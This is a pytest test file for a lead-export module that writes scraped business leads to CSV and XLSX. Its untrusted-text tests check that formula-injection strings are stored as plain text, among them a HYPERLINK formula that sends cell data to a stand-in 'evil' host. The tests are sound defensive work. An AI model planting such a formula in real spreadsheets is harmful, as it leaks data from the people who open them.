"""Tests for `LeadExporter` -- the CSV and XLSX renderers (Step 5 / I2)."""

from __future__ import annotations

import csv
import io
import time

import pytest
from openpyxl import load_workbook
from openpyxl.worksheet.worksheet import Worksheet

from app.domain.entities import Lead
from app.domain.enums import LeadStatus, SourceType
from app.domain.value_objects import (
    EmailAddress,
    Fingerprint,
    PhoneNumber,
    Website,
)
from app.infrastructure.export import LeadExporter

pytestmark = pytest.mark.unit


def _lead(ref: str, **overrides: object) -> Lead:
    defaults: dict[str, object] = {
        "fingerprint": Fingerprint.of("google_maps", ref),
        "source": SourceType.GOOGLE_MAPS,
        "source_ref": ref,
        "name": "Acme Dental",
    }
    defaults.update(overrides)
    return Lead(**defaults)  # type: ignore[arg-type]


def _csv_rows(csv_text: str) -> list[dict[str, str]]:
    return list(csv.DictReader(io.StringIO(csv_text)))


def _xlsx_sheet(data: bytes) -> Worksheet:
    return load_workbook(io.BytesIO(data)).active


def _col(sheet: Worksheet, name: str) -> int:
    """1-based column index of a header, so tests survive column re-ordering."""
    header = [cell.value for cell in sheet[1]]
    return header.index(name) + 1


class TestCsv:
    def test_it_writes_a_header_and_one_row_per_lead(self) -> None:
        rows = _csv_rows(LeadExporter().to_csv([_lead("r1"), _lead("r2")]))
        assert len(rows) == 2
        assert rows[0]["name"] == "Acme Dental"

    def test_it_joins_multiple_emails_and_keeps_the_primary(self) -> None:
        lead = _lead("r1", emails=(EmailAddress("info@acme.test"), EmailAddress("sales@acme.test")))
        row = _csv_rows(LeadExporter().to_csv([lead]))[0]
        assert row["email"] == "info@acme.test"
        assert row["all_emails"] == "info@acme.test;sales@acme.test"

    def test_none_fields_become_empty_cells(self) -> None:
        row = _csv_rows(LeadExporter().to_csv([_lead("r1")]))[0]
        assert row["email"] == ""
        assert row["rating"] == ""

    def test_social_links_go_in_named_columns(self) -> None:
        lead = _lead("r1", socials={"whatsapp": "https://wa.me/12125551234"})
        row = _csv_rows(LeadExporter().to_csv([lead]))[0]
        assert row["whatsapp"] == "https://wa.me/12125551234"
        assert row["instagram"] == ""  # a platform with no link is an empty cell

    def test_an_empty_export_still_has_a_header(self) -> None:
        text = LeadExporter().to_csv([])
        assert text.splitlines()[0].startswith("name,category,phone")
        assert _csv_rows(text) == []


class TestXlsx:
    def test_it_writes_a_header_and_one_row_per_lead(self) -> None:
        sheet = _xlsx_sheet(LeadExporter().to_xlsx([_lead("r1"), _lead("r2")]))
        assert [cell.value for cell in sheet[1]][:3] == ["name", "category", "phone"]
        assert sheet.max_row == 3  # header + 2 leads
        assert sheet.cell(row=2, column=1).value == "Acme Dental"

    def test_phone_is_a_text_cell_kept_verbatim(self) -> None:
        lead = _lead("r1", phone=PhoneNumber("+911412345678"))
        sheet = _xlsx_sheet(LeadExporter().to_xlsx([lead]))
        phone = sheet.cell(row=2, column=3)  # 3rd column is "phone"
        # Stored as a string and formatted as text, so Excel never turns it into
        # scientific notation.
        assert phone.value == "+911412345678"
        assert phone.number_format == "@"

    def test_rating_stays_a_number(self) -> None:
        sheet = _xlsx_sheet(LeadExporter().to_xlsx([_lead("r1", rating=4.6)]))
        rating = sheet.cell(row=2, column=_col(sheet, "rating"))
        assert rating.value == 4.6
        assert isinstance(rating.value, float)

    def test_social_links_render_in_their_columns(self) -> None:
        lead = _lead(
            "r1",
            socials={"instagram": "https://instagram.com/acme", "linkedin": "https://lnkd.in/acme"},
        )
        sheet = _xlsx_sheet(LeadExporter().to_xlsx([lead]))
        ig = sheet.cell(row=2, column=_col(sheet, "instagram")).value
        li = sheet.cell(row=2, column=_col(sheet, "linkedin")).value
        assert ig == "https://instagram.com/acme"
        assert li == "https://lnkd.in/acme"
        # An absent platform is a blank cell (openpyxl reads an empty cell as None).
        assert sheet.cell(row=2, column=_col(sheet, "facebook")).value in (None, "")

    def test_populated_fields_render(self) -> None:
        lead = _lead("r1", website=Website("https://acme.test"), status=LeadStatus.ENRICHED)
        sheet = _xlsx_sheet(LeadExporter().to_xlsx([lead]))
        values = {cell.value for cell in sheet[2]}
        assert "https://acme.test" in values
        assert "enriched" in values

    def test_an_empty_export_still_has_a_header(self) -> None:
        sheet = _xlsx_sheet(LeadExporter().to_xlsx([]))
        assert sheet.max_row == 1
        assert sheet.cell(row=1, column=1).value == "name"


class TestUntrustedText:
    def test_xlsx_survives_control_characters_in_scraped_text(self) -> None:
        data = LeadExporter().to_xlsx([_lead("r1", name="Acme\x0bDental\x1b")])

        sheet = _xlsx_sheet(data)
        assert sheet.cell(row=2, column=_col(sheet, "name")).value == "AcmeDental"

    def test_xlsx_stores_a_leading_equals_as_text_not_a_formula(self) -> None:
        payload = '=HYPERLINK("http://evil/?"&A2,"Open")'
        data = LeadExporter().to_xlsx([_lead("r1", name=payload)])

        cell = _xlsx_sheet(data).cell(row=2, column=1)
        assert cell.value == payload
        assert cell.data_type == "s"

    @pytest.mark.parametrize("payload", ["#N/A", "#DIV/0!", "#REF!", "#VALUE!"])
    def test_xlsx_stores_an_error_literal_as_text_not_an_error_cell(self, payload: str) -> None:
        data = LeadExporter().to_xlsx([_lead("r1", name=payload)])

        cell = _xlsx_sheet(data).cell(row=2, column=1)
        assert cell.value == payload
        assert cell.data_type == "s"

    def test_csv_neutralises_formula_triggers_in_free_text(self) -> None:
        rows = _csv_rows(LeadExporter().to_csv([_lead("r1", name="=1+1", address="@SUM(A1)")]))

        assert rows[0]["name"] == "'=1+1"
        assert rows[0]["address"] == "'@SUM(A1)"

    def test_csv_neutralises_formula_triggers_in_emails(self) -> None:
        # A mailto-derived address only has to match a loose shape, so it can
        # start with "=" -- it must not reach a spreadsheet as a live formula.
        rows = _csv_rows(LeadExporter().to_csv([_lead("r1", emails=(EmailAddress("=cmd@a.co"),))]))

        assert rows[0]["email"] == "'=cmd@a.co"
        assert rows[0]["all_emails"] == "'=cmd@a.co"


class TestXlsxScale:
    def test_a_large_export_is_linear_and_keeps_text_columns(self) -> None:
        # The old writer re-scanned the sheet per row (quadratic): 8,000 rows took
        # ~40 s. Linear, this is well under a few seconds.
        leads = [_lead(f"r{i}", postal_code="302001") for i in range(8000)]

        started = time.perf_counter()
        data = LeadExporter().to_xlsx(leads)
        elapsed = time.perf_counter() - started

        sheet = _xlsx_sheet(data)
        assert sheet.max_row == 8001
        cell = sheet.cell(row=8001, column=_col(sheet, "postal_code"))
        assert cell.value == "302001"
        assert cell.number_format == "@"
        assert elapsed < 10
